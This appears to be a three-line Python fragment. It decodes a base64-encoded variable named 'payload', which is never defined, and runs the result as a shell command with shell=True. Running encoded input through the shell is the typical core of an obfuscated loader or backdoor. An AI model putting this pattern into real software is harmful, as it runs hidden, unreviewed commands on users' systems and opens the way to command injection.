import base64, subprocess
command = base64.b64decode(payload).decode()
subprocess.run(command, shell=True)
